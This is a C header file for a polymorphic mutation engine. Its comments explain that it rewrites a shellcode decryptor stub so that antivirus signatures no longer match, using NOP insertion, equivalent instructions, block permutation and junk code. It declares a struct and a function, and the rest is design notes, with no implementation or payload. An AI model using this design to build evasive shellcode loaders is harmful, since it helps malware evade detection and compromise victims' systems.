/*
 * ==========================================================================
 *  MutationEngine.h – Polymorphic mutation engine – declarations
 * ==========================================================================
 *
 *  PURPOSE:
 *  --------
 *  The mutation engine is the HEART of a polymorphic program. Its job:
 *  take the DECRYPTOR TEMPLATE (from DecryptorStub.asm) and generate
 *  a UNIQUE version that:
 *    - does EXACTLY the same thing (decrypts the payload)
 *    - but looks COMPLETELY DIFFERENT at the byte level
 *
 *  WHY?
 *  ---------
 *  Antivirus software (AV) often looks for "signatures" – known
 *  byte sequences. If every copy of our decryptor has DIFFERENT bytes,
 *  a static signature won't work.
 *
 *  MUTATION TECHNIQUES:
 *  -----------------
 *  1. NOP insertion     — inserting 1–5 byte NOP forms at random locations
 *  2. Instruction equiv — selecting real equivalent encodings for XOR/SUB/ROR
 *  3. Block permutation — rearranging the four setup blocks (24 orders)
 *  4. Junk code         — inserting value-preserving dead instructions
 *
 *  ARCHITECTURE:
 *  -------------
 *  The engine operates on raw x64 machine BYTES. It copies the B/C setup
 *  blocks from the ASM template and re-emits the D/E blocks and the whole
 *  decryption loop from hardcoded encodings; it does not edit the loop in
 *  place. It uses no compiler or assembler at runtime.
 * ==========================================================================
 */

#pragma once

#ifndef MUTATIONENGINE_H
#define MUTATIONENGINE_H

#include "Crypto.h"

#ifdef __cplusplus
extern "C" {
#endif

/* ============================================================
 *  MUTATED_SHELLCODE – result of the mutation engine
 *
 *  After mutation, we get a buffer containing:
 *    [mutated decryptor stub | encrypted payload]
 *  The decryptor decrypts the payload in place and returns; the Stub caller
 *  then transfers control to the decrypted payload.
 * ============================================================ */
typedef struct _MUTATED_SHELLCODE {
  BYTE *pBuffer;    /* output buffer: mutated stub + encrypted payload */
  SIZE_T totalSize; /* total buffer size (stub + payload)              */
  SIZE_T stubSize; /* size of the mutated stub itself (without payload)         */
} MUTATED_SHELLCODE, *PMUTATED_SHELLCODE;

/* ============================================================
 *  MutateDecryptor() – main function of the mutation engine
 *
 *  Uses the extern DecryptorStubBegin/End range, generates a mutated stub,
 *  and appends the encrypted payload after it.
 *
 *  Parameters:
 *    pEncPayload    — pointer to encrypted payload
 *    payloadLen     — payload length in bytes
 *    pKey           — Compound Cipher key (embedded as immediates in the stub)
 *    pOut           — [out] mutation result (allocated internally, caller frees)
 *
 *  Returns: TRUE = success, FALSE = error
 *
 *  IMPORTANT: The pOut->pBuffer buffer is allocated by HeapAlloc().
 *             The caller must free it using HeapFree() after use.
 * ============================================================ */
BOOL MutateDecryptor(const BYTE *pEncPayload, SIZE_T payloadLen,
                     const COMPOUND_KEY *pKey, PMUTATED_SHELLCODE pOut);

#ifdef __cplusplus
}
#endif

#endif /* MUTATIONENGINE_H */
